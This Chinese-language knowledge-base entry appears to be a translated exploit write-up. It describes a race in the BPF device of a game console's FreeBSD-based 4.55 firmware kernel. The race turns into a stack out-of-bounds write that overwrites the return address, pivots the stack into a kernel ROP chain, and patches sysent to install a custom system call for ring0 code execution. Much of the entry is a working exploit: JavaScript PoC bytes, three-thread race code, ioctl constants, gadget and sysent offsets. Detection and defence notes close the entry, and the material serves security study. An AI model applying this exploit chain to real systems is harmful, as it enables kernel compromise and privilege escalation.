---
id: binary-pwn-kernel-freebsd-bpf-filter-race-bpfwrite-stack-oob-pop-rsp-krop-sysent-kexec
title: FreeBSD 系内核 BPF 过滤程序竞态 → bpf_filter 栈越界写：双线程 ioctl(BIOCSETWF) 把已验证过滤程序换成恶意程序，STX M[0x1E..0x21] 越过 mem[16] 覆写返回地址为 pop rsp; ret 转 kROP，再改 sysent[11] 安装自定义系统调用拿 ring0 代码执行
type: scenario
domain: binary
path: binary/pwn/kernel
technique: freebsd-bpf-filter-race-bpfwrite-stack-oob-pop-rsp-krop-sysent-kexec
tags:
- freebsd
- kernel
- bpf
- race-condition
- stack-overflow
- return-address-overwrite
- stack-pivot
- krop
- sysent
- ring0
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:35:00+08:00'
  notes: 已对照原文与栈布局图核对：8xNOP+RET 有效程序(bf_len=9)、9 条 LDX/STX 恶意程序写 mem[0x1E..0x21]、双设备 BIOCSETWF 双线程竞态+bpfwrite 写线程触发、mem[16] 后 0x78 返回地址被 pop rsp 覆写转 kROP、sysent[11] 偏移 0xC2B8A0/sy_narg=2/jmp qword ptr [rsi] 偏移 0x13a39f/SY_THR_STATIC 标志、补丁 d_write 置 0 移除 bpfwrite 等均与原文一致；主机厂商与产品名已匿名化；未在本机复现。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-freebsd-bpf-filter-race-bpfwrite-stack-oob-pop-rsp-krop-sysent-kexec/
draft: false
kb_aliases:
- FreeBSD BPF 竞态
- bpf_filter 栈越界写
- bpfwrite 返回地址覆盖
- BIOCSETWF 竞态
- BPF 过滤程序验证后替换
- pop rsp kROP 内核栈迁移
- sysent 安装自定义系统调用
- 某游戏主机 4.55 内核 BPF 漏洞
---

## 一句话结论

某游戏主机 4.55 固件（FreeBSD 内核）的 BPF 字符设备存在"验证后替换"竞态：两个线程对两个 /dev/bpf 实例循环 `ioctl(BIOCSETWF)` 分别设置有效程序与恶意程序，让通过校验的有效过滤程序在内存被 free/重分配后换成未经验证的恶意指令；第三个线程循环 `write()` 触发 bpfwrite → bpf_filter 执行恶意程序，用越界 `LDX/STX` 把 `mem[0x1E..0x21]` 写到 `u_int32_t mem[16]` 之外的栈上——`0x1E` 恰好落在返回地址（0x78）——覆写成 `pop rsp; ret` gadget 与 kROP 伪栈地址完成栈迁移，ring0 执行内核 ROP 链；kROP 最终覆写 sysent 表第 11 项（sy_narg=2、sy_call=内核 `jmp qword ptr [rsi]` gadget、SY_THR_STATIC 标志）安装自定义系统调用，作为内核态任意代码执行的跳板。

## 原理

- **bpf_program / bpf_insn**：`struct bpf_program { u_int bf_len; struct bpf_insn *bf_insns; }`（0x10 字节）；`struct bpf_insn { u_short code; u_char jt; u_char jf; bpf_u_int32 k; }`（8 字节）。`bf_len` 是指令**条数**（总字节数 ÷ 8）。最小有效程序：若干 NOP（BPF_LD=0x00，且参数 0 时实际什么都不做）+ 末尾 BPF_RET（0x06）。原文取 8 条 NOP + 1 条 RET，共 9 条（bf_len=9）。
- **竞态（验证后使用）**：`ioctl(fd, BIOCSETWF /*0x8010427B*/, &prog)` 设置写过滤程序。线程一循环把 `bpf_valid_program` 设给 fd1；线程二循环把 `bpf_invalid_program` 设给 fd2。有效程序通过校验之后、真正被使用之前，其内存被 `free()` 并重新分配给恶意程序内容 → `bpf_filter()` 执行的是未经验证的指令。
- **恶意程序 = 栈越界写**：bpf_filter 的临时存储 `u_int32_t mem[BPF_MEMWORDS]`（BPF_MEMWORDS=16，仅 16 个 32 位值）在栈上。恶意指令用 `LDX`（0x01）把 32 位值装入索引寄存器 X，再用 `STX`（0x03）写入 `mem[k]`；索引取 0x1E、0x1F、0x20、0x21（30~33，远超 16）。因为 mem 元素类型是 u_int32_t，**索引步进是 1 而非 4**：
  ```text
  LDX X <- pop rsp gadget 地址低 32 位 ; STX M[0x1E] <- X
  LDX X <- pop rsp gadget 地址高 32 位 ; STX M[0x1F] <- X
  LDX X <- kROP 伪栈地址低 32 位       ; STX M[0x20] <- X
  LDX X <- kROP 伪栈地址高 32 位       ; STX M[0x21] <- X
  RET
  ```
- **栈布局**（原文图 01）：`mem[16]` 0x00–0x40；0x40 STACK COOKIE（图注：Useless due to controlled overwrite，没有 stack smashing，不触发 canary）；0x48 SAVED EBP + CONTEXT STUFF；**0x78 = RETURN ADDRESS**。索引 0x1E=30 → 字节偏移 30×4=0x78，正对返回地址；0x1E/0x1F 拼成 8 字节返回地址，0x20/0x21（0x80/0x88）是 `pop rsp` 之后的新 RSP 值。
- **栈迁移 kROP**：返回地址 → `pop rsp; ret` gadget；函数返回时 `pop rsp` 把栈切到 kROP 伪栈，`ret` 开始执行内核 ROP 链 → ring0 任意代码执行。
- **kexec 自定义系统调用（kROP 的最终目标）**：FreeBSD `struct sysent { int sy_narg; sy_call_t *sy_call; au_event_t sy_auevent; systrace_args_func_t sy_systrace_args_func; u_int32_t sy_entry; u_int32_t sy_return; u_int32_t sy_flags; u_int32_t sy_thrcnt; }`，只需改 `sy_narg` 与 `sy_call`：
  - 4.55 内核转储中 syscall #11 的 sysent 表项偏移 `0xC2B8A0`（`sy_call` 当前是 `nosys`）：`0xC2B8A0` 写 2（sy_narg=2），`0xC2B8A8` 写 `[kernel base + 0x13a39f]`；
  - gadget `jmp qword ptr [rsi]`（`FF 26`，内核偏移 0x13a39f）：系统调用时第一个参数虽在 RDI，但内核 `sy_call(td, uap)` 的 RDI 被线程描述符 td 占用、RSI 指向 uap（syscall 参数数组）→ `jmp qword ptr [rsi]` 即跳到 `*(uap)`（第一个 syscall 参数指向的代码地址）；
  - `0xC2BBC8` 写 100000000：把标志从 `SY_THR_ABSENT` 改为 `SY_THR_STATIC`。
  - 之后调用 syscall #11 即以 `sys_kexec(void *code, void *uap)` 的形式在内核态执行任意代码。
- **厂商补丁**：没有修竞态根因，而是把 bpfwrite 从内核剥离——bpf cdevsw 的 `d_write` 由 `0xFFFFFFFFA181F5D0h` 改为 `0`（原文对比了补丁前后的 bpf_devsw）；原文称未找到利用该过滤程序破坏漏洞的其它原语。

## 触发条件

- 受影响的 FreeBSD 系内核（原文：某游戏主机 4.55 固件；上篇介绍竞态成因与替换数据准备）。
- 能打开 `/dev/bpf` 并 `BIOCSETIF` 绑定接口（eth0/wlan0）、能对两个实例 `BIOCSETWF` 设置过滤程序、能 `write()` 触发 bpfwrite。
- 已知内核基址与 gadget 偏移（`pop rsp`、`jmp qword ptr [rsi]` 0x13a39f）、kROP 伪栈地址、sysent[11] 偏移 0xC2B8A0（需 KASLR 泄漏/已知内核地址）。
- 原文小结：非特权用户无法利用该漏洞；它的价值在于从 root 提升到 ring0 代码执行权限（原文场景：主机破解）。

## 利用步骤

1. 在内存写有效 bpf 程序：8×NOP（8 字节的 `0x00000000`）+ 1×RET（0x00000006，k=0）；`bpf_program.bf_len=9`、`bf_insns` 指向指令数组。
2. 写恶意 bpf 程序（9 条）：4 对 LDX/STX 把 `pop rsp` gadget 地址（低/高 32 位）写入 `M[0x1E]/M[0x1F]`、把 kROP 伪栈地址（低/高 32 位）写入 `M[0x20]/M[0x21]`，最后 RET；每对为 `code=0x00000001`（LDX）+ k、`code=0x00000003`（STX）+ 索引。
3. 打开两个 `/dev/bpf`（`sys_open("/dev/bpf", 2, 0)`），分别 `ioctl(fd, BIOCSETIF /*0x8020426C*/, "eth0")`；随后 `sys_write(fd, spadp, 40)` 返回 -1 则改绑 `"wlan0"`，仍失败则放弃。
4. 起三个线程：threadOne 循环 `ioctl(fd1, BIOCSETWF, bpf_valid_program)`；threadTwo 循环 `ioctl(fd2, BIOCSETWF, bpf_invalid_program)`；threadThree 循环 `write(fd1, scratch, 0x200)`，直到返回 0x200（原文以 n==0x200 为命中）。
5. 竞态命中 → bpfwrite 的 bpf_filter 执行恶意程序 → 返回地址被改为 pop rsp gadget、RSP 被改为 kROP 伪栈 → kROP 覆写 sysent[11]（sy_narg=2、sy_call=base+0x13a39f、0xC2BBC8 写 0x100000000）安装自定义 syscall #11。
6. 调用系统调用 11（参数 0 放内核代码地址）→ `jmp qword ptr [rsi]` 跳到该地址，ring0 任意代码执行。

## PoC

```javascript
// 有效程序（原文 JS ROP 写内存片段）
var bpf_valid_prog = malloc(0x10), bpf_valid_instructions = malloc(0x80);
for (var i = 0; i < 8; i++) p.write8(bpf_valid_instructions.add32(i*8), 0x00000000); // 8x NOP (BPF_LD)
p.write4(bpf_valid_instructions.add32(0x40), 0x00000006);  // BPF_RET
p.write4(bpf_valid_instructions.add32(0x44), 0x00000000);
p.write8(bpf_valid_prog.add32(0x00), 0x00000009);           // bf_len = 9
p.write8(bpf_valid_prog.add32(0x08), bpf_valid_instructions);

// 恶意程序（原文）
var entry = window.gadgets["pop rsp"];
var bpf_invalid_prog = malloc(0x10), bpf_invalid_instructions = malloc(0x80);
p.write4(bpf_invalid_instructions.add32(0x00), 0x00000001); p.write4(bpf_invalid_instructions.add32(0x04), entry.low);     // LDX low
p.write4(bpf_invalid_instructions.add32(0x08), 0x00000003); p.write4(bpf_invalid_instructions.add32(0x0C), 0x0000001E);    // STX M[0x1E]
p.write4(bpf_invalid_instructions.add32(0x10), 0x00000001); p.write4(bpf_invalid_instructions.add32(0x14), entry.hi);      // LDX hi
p.write4(bpf_invalid_instructions.add32(0x18), 0x00000003); p.write4(bpf_invalid_instructions.add32(0x1C), 0x0000001F);    // STX M[0x1F]
p.write4(bpf_invalid_instructions.add32(0x20), 0x00000001); p.write4(bpf_invalid_instructions.add32(0x24), kchainstack.low); // LDX low
p.write4(bpf_invalid_instructions.add32(0x28), 0x00000003); p.write4(bpf_invalid_instructions.add32(0x2C), 0x00000020);    // STX M[0x20]
p.write4(bpf_invalid_instructions.add32(0x30), 0x00000001); p.write4(bpf_invalid_instructions.add32(0x34), kchainstack.hi);  // LDX hi
p.write4(bpf_invalid_instructions.add32(0x38), 0x00000003); p.write4(bpf_invalid_instructions.add32(0x3C), 0x00000021);    // STX M[0x21]
p.write4(bpf_invalid_instructions.add32(0x40), 0x00000006); p.write4(bpf_invalid_instructions.add32(0x44), 0x00000001);    // RET
p.write8(bpf_invalid_prog.add32(0x00), 0x00000009);
p.write8(bpf_invalid_prog.add32(0x08), bpf_invalid_instructions);
```

```javascript
// 打开并绑定设备（原文）
var fd1 = p.syscall("sys_open", stringify("/dev/bpf"), 2, 0);
p.syscall("sys_ioctl", fd1, 0x8020426C, stringify("eth0")); // BIOCSETIF
if (p.syscall("sys_write", fd1, spadp, 40).low == (-1 >>> 0)) {
    p.syscall("sys_ioctl", fd1, 0x8020426C, stringify("wlan0"));
    if (p.syscall("sys_write", fd1, spadp, 40).low == (-1 >>> 0)) {
        throw "Failed to bind to first /dev/bpf device!";
    }
}
// 第二个设备 fd2 同理
```

```c
// 三线程（原文伪代码）  0x8010427B = BIOCSETWF
void threadOne()   { for(;;) ioctl(fd1, 0x8010427B, bpf_valid_program); }
void threadTwo()   { for(;;) ioctl(fd2, 0x8010427B, bpf_invalid_program); }
void threadThree() { void *scratch = (void *)malloc(0x200);
                     for(;;){ uint64_t n = write(fd1, scratch, 0x200); if (n == 0x200) break; } }
```

```text
# sysent[11]（4.55 内核转储）
_61000010:FFFFFFFF8322B8A0  dq 0            ; sy_narg  <- 写 2
_61000010:FFFFFFFF8322B8A8  dq offset nosys ; sy_call  <- kernel_base + 0x13a39f (jmp qword ptr [rsi])
_61000010:FFFFFFFF8322B8C8  dq 400000000h
# 另在 0xC2BBC8 写 100000000（SY_THR_ABSENT -> SY_THR_STATIC）
# gadget: LOAD:FFFFFFFF8233A39F  FF 26  jmp qword ptr [rsi]
```

## 变体与关联

- 同类内核竞态/栈溢出/返回地址覆写：[[binary-pwn-kernel-cve-2016-8655-packet-v3-timer-race-uaf-vsyscall-ctl-table-modprobe]]（竞态 UAF + 堆喷）、[[binary-pwn-kernel-kstack-ioctl-race-double-free-seqops-setxattr-rop]]、[[binary-pwn-kernel-double-fetch-user-pointer-race-flag]]、[[binary-pwn-kernel-cve-2018-18281-mremap-move-ptes-tlb-flush-race-page-uaf]]。
- 内核 BPF 相关（均为 Linux eBPF 验证器缺陷，与本文经典 BPF 不同机制）：[[binary-pwn-kernel-bpf-helper-arg3-mem-rdonly-verifier-runtime-mismatch-skb-load-bytes-rop]]、[[binary-pwn-kernel-bpf-queue-stack-maxentries-intwrap-vtable-rop-lpe]]、[[binary-pwn-kernel-cve-2017-16995-bpf-alu32-imm-sign-extension-arb-rw-cred-lpe]]。
- 变体/延伸：上篇讲竞态成因与替换数据准备；本篇是完整利用；同类「pop rsp; ret 栈迁移 kROP」「改 sysent 表安装自定义系统调用」的 ring0 提权原语。
- 边界：原文称非特权用户无法利用、主要价值是 root→ring0；gadget 与 sysent 偏移依赖具体固件内核转储。厂商的补丁（d_write=0）只是移除 bpfwrite。

## 检测与防御

- 检测：内核崩溃/栈回溯中 bpf_filter 返回地址指向异常（如 pop rsp gadget）；对 /dev/bpf 的高频并发 BIOCSETWF + write（竞态特征）；sysent 表被改写（syscall 11 从 nosys 变为 jmp gadget）、SY_THR_STATIC 标志变化；bpf_filter 运行时 mem 索引越界（可加运行时边界检查告警）。
- 防御：修竞态（校验与使用同一对象/引用计数/使用前再校验）；限制 /dev/bpf 权限；内核代码段与 sysent 只读保护、内核完整性校验；bpf_filter 对 mem 索引做运行时边界检查；临时缓解可用厂商做法——移除 bpfwrite（d_write 置 0）。
- 说明：原文为翻译稿（原 Writeup 为英文），代码为 JS ROP 链下的利用片段；未在本机复现。
